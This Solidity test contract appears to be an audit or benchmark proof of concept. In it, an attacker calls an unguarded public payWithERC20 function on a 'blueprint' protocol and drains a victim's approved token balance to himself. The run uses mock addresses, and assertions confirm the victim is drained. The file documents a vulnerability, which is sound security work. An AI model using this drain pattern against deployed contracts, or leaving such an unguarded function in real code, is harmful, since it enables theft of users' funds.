// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_583_L01b3_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal owner setup: enable payment token and set realistic cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves the protocol (normal setup for agent creation)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attack: payWithERC20 is public with no access control; anyone can
        // pull from any address that has approved the protocol.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertEq(victimAfter, victimBefore - 1000e18, "victim not drained");
        assertEq(attackerAfter, attackerBefore + 1000e18, "attacker not enriched");
    }
}
